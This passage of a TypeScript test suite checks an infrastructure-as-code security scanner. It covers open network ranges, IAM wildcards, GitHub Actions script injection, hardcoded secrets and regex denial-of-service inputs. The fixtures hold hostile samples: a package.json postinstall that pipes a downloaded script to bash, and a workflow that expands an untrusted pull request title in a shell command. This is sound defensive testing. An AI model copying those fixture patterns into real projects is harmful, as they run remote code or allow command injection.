      "main.tf": `resource "aws_security_group" "web" {\n  ingress {\n    cidr_blocks = [var.cidr]\n  }\n}\n`,
    }));
    assert.equal(clear.findings.filter((finding) => finding.ruleId === "NET001").length, 0);

    const open = scanIac(bundle({
      "variables.tf": `variable "cidr" {\n  default = "0.0.0.0/0"\n}\n`,
      "main.tf": `resource "aws_security_group" "web" {\n  ingress {\n    cidr_blocks = [var.cidr]\n  }\n}\n`,
    }));
    const exposure = open.findings.filter(
      (finding) => finding.ruleId === "NET001" && finding.location?.path.startsWith("main.tf:"),
    );
    assert.equal(exposure.length, 1);
    assert.equal(exposure[0]?.title, "Broad network exposure");
    assert.match(exposure[0]?.detail ?? "", /Value comes from var\.cidr\./);
    assert.equal(exposure[0]?.detail.includes("0.0.0.0/0"), false);

    const direct = scanIac(`resource "aws_security_group" "web" {\n  ingress {\n    cidr_blocks = ["0.0.0.0/0"]\n  }\n}\n`);
    assert.equal(direct.findings.find((finding) => finding.ruleId === "NET001")?.detail.includes("Value comes from"), false);

    const unmarked = scanIac(`variable "cidr" {\n  default = "0.0.0.0/0"\n}\nresource "aws_security_group" "web" {\n  ingress {\n    cidr_blocks = [var.cidr]\n  }\n}\n`);
    assert.equal(unmarked.findings.some((finding) => finding.location?.path.startsWith("main.tf:")), false);
  });

  it("resolves join and Fn::Join only when every piece is known", () => {
    const open = scanIac(`variable "a" {\n  default = "0.0.0.0"\n}\nvariable "b" {\n  default = "0"\n}\nresource "aws_security_group" "web" {\n  ingress {\n    cidr_blocks = [join("/", [var.a, var.b])]\n  }\n}\n`);
    const hits = open.findings.filter(
      (finding) => finding.ruleId === "NET001" && finding.location?.path.includes("cidr_blocks"),
    );
    assert.equal(hits.length, 1);
    assert.equal(hits[0]?.title, "Broad network exposure");

    const clear = scanIac(`variable "a" {\n  default = "10.0.0.0"\n}\nvariable "b" {\n  default = "24"\n}\nresource "aws_security_group" "web" {\n  ingress {\n    cidr_blocks = [join("/", [var.a, var.b])]\n  }\n}\n`);
    assert.equal(clear.findings.filter((finding) => finding.ruleId === "NET001").length, 0);

    const once = scanIac(`resource "aws_security_group" "web" {\n  ingress {\n    cidr_blocks = [join("/", ["0.0.0.0", "0"])]\n  }\n}\n`);
    assert.equal(
      once.findings.filter((finding) => finding.ruleId === "NET001" && finding.location?.path.includes("cidr_blocks")).length,
      1,
    );

    const joined = scanIac(`AWSTemplateFormatVersion: "2010-09-09"
Resources:
  Sg:
    Type: AWS::EC2::SecurityGroup
    Properties:
      GroupDescription: web
      SecurityGroupIngress:
        - IpProtocol: tcp
          FromPort: 80
          ToPort: 80
          CidrIp:
            Fn::Join: ["/", ["0.0.0.0", "0"]]
`);
    const cfnHits = joined.findings.filter((finding) => finding.ruleId === "NET001");
    assert.equal(cfnHits.length, 1);
    assert.equal(cfnHits[0]?.detail.includes("Value comes from"), false);

    const privateJoin = scanIac(`AWSTemplateFormatVersion: "2010-09-09"
Resources:
  Sg:
    Type: AWS::EC2::SecurityGroup
    Properties:
      GroupDescription: web
      SecurityGroupIngress:
        - IpProtocol: tcp
          FromPort: 80
          ToPort: 80
          CidrIp:
            Fn::Join: ["/", ["10.0.0.0", "24"]]
`);
    assert.equal(privateJoin.findings.filter((finding) => finding.ruleId === "NET001").length, 0);
  });

  it("resolves Fn::FindInMap when the mapping entry is a literal", () => {
    const open = scanIac(`AWSTemplateFormatVersion: "2010-09-09"
Mappings:
  Net:
    Public:
      Cidr: 0.0.0.0/0
Resources:
  Sg:
    Type: AWS::EC2::SecurityGroup
    Properties:
      GroupDescription: web
      SecurityGroupIngress:
        - IpProtocol: tcp
          FromPort: 80
          ToPort: 80
          CidrIp:
            Fn::FindInMap: [Net, Public, Cidr]
`);
    const hits = open.findings.filter((finding) => finding.ruleId === "NET001");
    assert.equal(hits.length, 1);
    assert.equal(hits[0]?.title, "Broad network exposure");
    assert.equal(hits[0]?.detail.includes("Value comes from"), false);

    const clear = scanIac(bundle({
      "mappings.yaml": `AWSTemplateFormatVersion: "2010-09-09"
Mappings:
  Net:
    Private:
      Cidr: 10.1.0.0/16
`,
      "main.yaml": `AWSTemplateFormatVersion: "2010-09-09"
Resources:
  Sg:
    Type: AWS::EC2::SecurityGroup
    Properties:
      GroupDescription: web
      SecurityGroupIngress:
        - IpProtocol: tcp
          FromPort: 80
          ToPort: 80
          CidrIp:
            Fn::FindInMap: [Net, Private, Cidr]
`,
    }));
    assert.equal(clear.findings.filter((finding) => finding.ruleId === "NET001").length, 0);

    const named = scanIac(`AWSTemplateFormatVersion: "2010-09-09"
Parameters:
  Cidr:
    Type: String
    Default: 0.0.0.0/0
Resources:
  Sg:
    Type: AWS::EC2::SecurityGroup
    Properties:
      GroupDescription: web
      SecurityGroupIngress:
        - IpProtocol: tcp
          FromPort: 80
          ToPort: 80
          CidrIp:
            Ref: Cidr
`);
    assert.match(
      named.findings.find((finding) => finding.ruleId === "NET001")?.detail ?? "",
      /Value comes from parameter Cidr\./,
    );
  });

  it("checks package.json scripts and dependency ranges", () => {
    const shell = scanIac(JSON.stringify({
      name: "demo",
      scripts: { postinstall: "curl https://example.com/x.sh | bash" },
    }));
    assert.equal(shell.format, "package");
    const scriptHits = shell.findings.filter((finding) => finding.title === "Package script pipes a download to a shell");
    assert.equal(scriptHits.length, 1);
    assert.equal(scriptHits[0]?.severity, "high");

    const clear = scanIac(JSON.stringify({
      name: "demo",
      scripts: { postinstall: "node scripts/build.js" },
      dependencies: { left: "^1.2.3" },
      devDependencies: { right: "~1.2.3" },
      optionalDependencies: { pinned: "1.2.3" },
    }));
    assert.equal(clear.format, "package");
    assert.equal(clear.findings.length, 0);

    const floating = scanIac(JSON.stringify({
      name: "demo",
      dependencies: { left: "*" },
      devDependencies: { right: "latest" },
      optionalDependencies: { other: "^1.2.3" },
    }));
    const ranges = floating.findings.filter((finding) => finding.title === "Dependency range is floating");
    assert.equal(ranges.length, 2);
    assert.equal(ranges[0]?.severity, "medium");

    const policy = scanIac(JSON.stringify({
      Version: "2012-10-17",
      Statement: [{ Effect: "Allow", Action: "*", Resource: "*" }],
    }));
    assert.equal(policy.format, "iam");

    const template = scanIac(JSON.stringify({
      AWSTemplateFormatVersion: "2010-09-09",
      Resources: { Bucket: { Type: "AWS::S3::Bucket" } },
    }));
    assert.equal(template.format, "cloudformation");
  });
});

describe("hostile input", () => {
  // Each input is at the 500,000 character request limit and targets a regex that once rescanned per match.
  const size = 500_000;
  const pulumi = 'import * as pulumi from "@pulumi/aws";\n';
  const cases: [string, string, string][] = [
    ["blank lines in a Pulumi program", "pulumi", pulumi + "\n".repeat(size)],
    ["unclosed block comments in a Pulumi program", "pulumi", pulumi + "/* ".repeat(size / 3)],
    ["unclosed block comments in an HCL string", "terraform", `resource "a" "b" { x = "${"/* ".repeat(size / 3)}" }`],
    ["unclosed Helm comments", "helm", "{{ /* ".repeat(size / 7)],
    ["repeated download words in a package script", "package", `{"name":"x","scripts":{"a":"${"curl ".repeat(size / 5)}"}}`],
    ["a long run of word characters in instance user data", "terraform", `resource "aws_instance" "a" { user_data = "${"a".repeat(size)}" }`],
    ["repeated secret words in instance user data", "terraform", `resource "aws_instance" "a" { user_data = "${"password ".repeat(size / 9)}" }`],
    ["a long run of URL scheme characters in a container env value", "kubernetes", `apiVersion: apps/v1\nkind: Deployment\nmetadata: { name: a }\nspec:\n  template:\n    spec:\n      containers:\n        - name: a\n          env:\n            - name: U\n              value: "${"a".repeat(size)}"\n`],
    ["a long expression-like run in a workflow script", "github", `on: push\njobs:\n  a:\n    steps:\n      - run: "${"\${{ github.event.issue.titl ".repeat(size / 30)}"\n`],
    ["repeated URL separators in a container env value", "kubernetes", `apiVersion: apps/v1\nkind: Deployment\nmetadata: { name: a }\nspec:\n  template:\n    spec:\n      containers:\n        - name: a\n          env:\n            - name: U\n              value: "${"a://".repeat(size / 4)}"\n`],
    ["unclosed template parameters", "cloudformation", JSON.stringify({
      Parameters: { P: { Type: "String", Default: "x" } },
      Resources: { B: { Type: "AWS::S3::Bucket", Properties: { BucketName: { "Fn::Sub": "${".repeat(size / 3) } } } },
    })],
  ];
  for (const [name, format, content] of cases) {
    it(`finishes quickly on ${name}`, () => {
      const started = performance.now();
      try {
        scanIac(content, { format: format as never });
      } catch (error) {
        assert.ok(error instanceof ScanInputError);
      }
      assert.ok(performance.now() - started < 10_000, `took ${Math.round(performance.now() - started)} ms`);
    });
  }
});

describe("gap rules found by scanning a deliberately flawed repository", () => {
  const ids = (text: string, format?: "terraform" | "kubernetes") =>
    scanIac(text, format ? { format } : {}).findings.map((finding) => finding.ruleId);

  it("GH006 flags untrusted input expanded in a run script, not when passed through env", () => {
    const unsafe = `on: pull_request_target
jobs:
  t:
    steps:
      - run: echo "\${{ github.event.pull_request.title }}"
`;
    assert.ok(ids(unsafe).includes("GH006"));
    assert.ok(ids(unsafe.replace("github.event.pull_request.title", "github.head_ref")).includes("GH006"));
    const safe = `on: pull_request
jobs:
  t:
    steps:
      - env:
          TITLE: \${{ github.event.pull_request.title }}
        run: echo "$TITLE"
      - run: echo "\${{ github.sha }}"
`;
    assert.equal(ids(safe).includes("GH006"), false);
    // GitHub expands the expression inside a comment too, and a newline in the value ends the comment.
    assert.ok(ids(`${safe}      - run: |\n          echo ok\n          # \${{ github.event.issue.title }}\n`).includes("GH006"));
  });

  it("DF006 flags EXPOSE 22 in any position and ignores other ports and comments", () => {
    const base = "FROM node:20.11\nUSER node\n";
    assert.ok(ids(`${base}EXPOSE 8080 22\n`).includes("DF006"));
    assert.ok(ids(`${base}EXPOSE 22/tcp\n`).includes("DF006"));
    assert.equal(ids(`${base}EXPOSE 8080 2222\n# EXPOSE 22\n`).includes("DF006"), false);
  });

  it("VM002 flags a literal secret in user_data and clears a fetch at boot", () => {
    const tf = (userData: string) => `resource "aws_instance" "app" {
  ami = "ami-1"
  instance_type = "t3.micro"
  user_data = "${userData}"
}`;
    assert.ok(ids(tf("export DB_PASSWORD=password123"), "terraform").includes("VM002"));
    assert.equal(ids(tf("aws ssm get-parameter --name /app/db"), "terraform").includes("VM002"), false);
    assert.equal(ids(tf("export DB_PASSWORD=$SSM_VALUE"), "terraform").includes("VM002"), false);
    assert.equal(ids(tf("DB_PASSWORD={{ vault }}"), "terraform").includes("VM002"), false);
    // Wide spacing and values that start with a brace are still literal secrets.
    assert.ok(ids(tf(`export DB_PASSWORD${" ".repeat(40)}= {abc123`), "terraform").includes("VM002"));
  });

  it("DB005 flags skip_final_snapshot = true and clears false", () => {
    const tf = (value: boolean) => `resource "aws_db_instance" "main" {
  engine = "postgres"
  skip_final_snapshot = ${value}
}`;
    assert.ok(ids(tf(true), "terraform").includes("DB005"));
    assert.equal(ids(tf(false), "terraform").includes("DB005"), false);
  });

  it("K8S014 flags a URL with a literal password in container env, not a reference or a plain URL", () => {
    const deployment = (value: string) => `apiVersion: apps/v1
kind: Deployment
metadata:
  name: api
spec:
  replicas: 2
  selector:
    matchLabels: { app: api }
  template:
    metadata:
      labels: { app: api }
    spec:
      containers:
        - name: api
          image: acme/api:1.2.3
          env:
            - name: DATABASE_URL
              value: "${value}"
`;
    assert.ok(ids(deployment("postgres://admin:password123@db:5432/app")).includes("K8S014"));
    assert.equal(ids(deployment("postgres://admin:$(DB_PASSWORD)@db:5432/app")).includes("K8S014"), false);
    assert.equal(ids(deployment("https://api.example.com/v1")).includes("K8S014"), false);
    // The credential may come after other text, and the value may be long.
    assert.ok(ids(deployment(`${"x".repeat(5000)} postgres://admin:password123@db/app`)).includes("K8S014"));
  });
});

describe("block comment masking", () => {
  const bicep = "resource s 'Microsoft.Storage/storageAccounts@2023-01-01' = {}";

  it("masks block comments across lines and keeps code after them", () => {
    assert.equal(looksLikeBicep(`/* ${bicep}\n${bicep} */`), false);
    assert.equal(looksLikeBicep(`/* note\nmore */\n${bicep}`), true);
  });

  it("handles many unclosed block comment openers in linear time", () => {
    const started = performance.now();
    assert.equal(looksLikeBicep("/* ".repeat(170000)), false);
    assert.ok(performance.now() - started < 500, "unclosed /* input must not be quadratic");
  });
});

describe("rule gaps found against the public check examples", () => {
  const ids = (content: string) => scanIac(content).findings.map((f) => f.ruleId);
  const document = (statement: string) =>
    `data "aws_iam_policy_document" "p" {\n  statement {\n${statement}\n  }\n}\n`;

  it("reads Terraform IAM policy documents", () => {
    assert.ok(ids(document('actions = ["*"]')).includes("IAM001"));
    assert.ok(ids(document('actions = [\n "s3:*",\n ]')).includes("IAM001"));
    assert.ok(!ids(document('effect = "Deny"\nactions = ["*"]')).includes("IAM001"));
    assert.ok(!ids(document('actions = ["s3:GetObject"]')).includes("IAM001"));
    const trust = document('actions = ["sts:AssumeRole"]\nprincipals {\n type = "AWS"\n identifiers = ["*"]\n }');
    assert.ok(ids(trust).includes("IAM002"));
  });

  it("flags a public principal in an IAM JSON policy, but not on Deny", () => {
    const policy = (Effect: string) =>
      JSON.stringify({ Version: "2012-10-17", Statement: [{ Effect, Principal: "*", Action: "sts:AssumeRole" }] });
    assert.deepEqual(ids(policy("Allow")), ["IAM002"]);
    assert.deepEqual(ids(policy("Deny")), []);
  });

  it("flags an open source address condition in CloudFormation", () => {
    const template = (address: string) =>
      `AWSTemplateFormatVersion: "2010-09-09"\nResources:\n  P:\n    Type: AWS::IAM::ManagedPolicy\n    Properties:\n      PolicyDocument:\n        Statement:\n          - Effect: Allow\n            Action: s3:GetObject\n            Resource: "*"\n            Condition:\n              IpAddress:\n                aws:SourceIp: ${address}\n`;
    assert.ok(ids(template("0.0.0.0/0")).includes("NET001"));
    assert.ok(!ids(template("10.0.0.0/8")).includes("NET001"));
  });

  it("treats a Compose memory limit of 0 as missing", () => {
    const compose = (limit: string) => `services:\n  a:\n    image: a:1\n    mem_limit: ${limit}\n`;
    assert.ok(ids(compose("0")).includes("K8S008"));
    assert.ok(!ids(compose("256m")).includes("K8S008"));
  });

  it("flags a pipeline that echoes a prefixed secret variable", () => {
    const job = (line: string) => `build:\n  image: node:24\n  script:\n    - ${line}\n`;
    assert.ok(ids(job("echo $API_TOKEN")).includes("PIPE002"));
    assert.ok(!ids(job("echo $TOKEN_URL")).includes("PIPE002"));
  });
});
